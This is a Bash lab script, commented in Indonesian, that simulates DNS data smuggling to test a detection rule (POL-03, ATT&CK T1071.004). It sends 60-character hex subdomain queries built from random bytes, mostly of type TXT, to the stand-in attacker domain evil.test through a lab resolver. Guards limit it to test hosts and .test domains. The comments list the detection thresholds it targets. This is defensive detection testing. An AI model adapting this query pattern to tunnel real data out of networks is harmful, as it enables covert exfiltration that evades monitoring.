#!/usr/bin/env bash
# Kartu DNS SMUGGLING (POL-03, ATT&CK T1071.004).
# Meniru pencurian data yang diselundupkan lewat DNS: data dipecah, di-encode hex (huruf kecil+angka),
# dijadikan label subdomain panjang ke domain milik penyerang (*.evil.test, dijawab DNS penyerang di lab).
# Query wajib lewat resolver 172.16.10.53 (sesuai matriks zona), tidak langsung ke internet.
#
# Pakai:  sudo scenarios/dns_smuggling.sh [--host office] [--count 120] [--delay 0.5] [--domain evil.test]
# POL-03: label >= 40 karakter / entropi >= 3.5, > 100 query ke satu domain per 5 menit, banyak TXT.
# Label di sini 60 karakter hex (maks DNS 63), entropi +-3.8. Default 120 query dalam +-1 menit.
# Bukti: dns.log baris id.orig_h = IP host -> id.resp_h = 172.16.10.53; log penyerang:
#        sudo journalctl -u nfw-dns@inet -f
source "$(dirname "$(readlink -f "$0")")/lib.sh"

HOST=office ; COUNT=120 ; DELAY=0.5 ; DOMAIN=evil.test ; RESOLVER=172.16.10.53
while [ $# -gt 0 ]; do
  case "$1" in
    --host) HOST=$2; shift 2 ;;
    --count) COUNT=$2; shift 2 ;;
    --delay) DELAY=$2; shift 2 ;;
    --domain) DOMAIN=$2; shift 2 ;;
    *) die "opsi tidak dikenal: $1" ;;
  esac
done

require_root ; guard_host "$HOST" ; guard_dst "$RESOLVER"
[[ "$DOMAIN" == *.test || "$DOMAIN" == "evil.test" ]] || die "domain harus *.test (dicadangkan untuk pengujian)"

test_begin POL-03 dns_smuggling "$HOST" "$RESOLVER:53" "{\"count\":$COUNT,\"domain\":\"$DOMAIN\"}"
sess=$(head -c 3 /dev/urandom | od -An -tx1 | tr -d ' \n')
answered=0
for i in $(seq 1 "$COUNT"); do
  chunk=$(head -c 30 /dev/urandom | od -An -tx1 | tr -d ' \n')    # 30 byte -> 60 karakter hex
  qtype=TXT ; [ $((i % 4)) -eq 0 ] && qtype=A                       # 75% TXT
  if in_ns "$HOST" dig @"$RESOLVER" +time=2 +tries=1 +short "$chunk.$i.$sess.$DOMAIN" "$qtype" >/dev/null 2>&1; then
    answered=$((answered+1))
  fi
  [ $((i % 20)) -eq 0 ] && echo "query $i/$COUNT  $(date -u +%H:%M:%S)  contoh: $chunk.$i.$sess.$DOMAIN"
  sleep "$DELAY"
done
echo "query terkirim: $COUNT, mendapat jawaban: $answered"
